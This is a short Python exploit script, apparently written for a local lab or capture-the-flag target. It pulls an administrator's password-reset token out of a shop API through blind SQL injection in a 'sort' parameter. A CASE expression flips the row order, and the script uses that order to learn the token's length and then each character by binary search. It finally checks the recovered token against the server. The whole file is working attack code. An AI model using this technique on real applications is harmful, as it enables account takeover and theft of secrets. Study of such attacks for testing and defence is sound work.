# Reads the reset token one letter at a time, from nothing but the order of three rows.
# To watch it in Burp: http_proxy=http://127.0.0.1:8080 python3 extract.py
import json
import sys
from urllib.parse import quote
from urllib.request import urlopen

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:4403"
asked = 0

def true(question):
    global asked
    asked += 1
    sort = f"(case when ({question}) then id else -id end)"
    rows = json.load(urlopen(f"{BASE}/v1/orders?sort={quote(sort)}"))
    return rows[0]["id"] < rows[-1]["id"]

cell = "(select token from resets where email='admin@shop.test')"
length = next(n for n in range(1, 65) if true(f"length({cell})={n}"))
token = ""
for at in range(1, length + 1):
    low, high = 32, 126                      # halve the range until one letter is left
    while low < high:
        middle = (low + high) // 2
        if true(f"unicode(substr({cell},{at},1))>{middle}"): low = middle + 1
        else: high = middle
    token += chr(low)
print(f"{token}  ({asked} requests)")
print("the server says it is", "right" if json.load(urlopen(f"{BASE}/check?token={token}"))["right"] else "wrong")
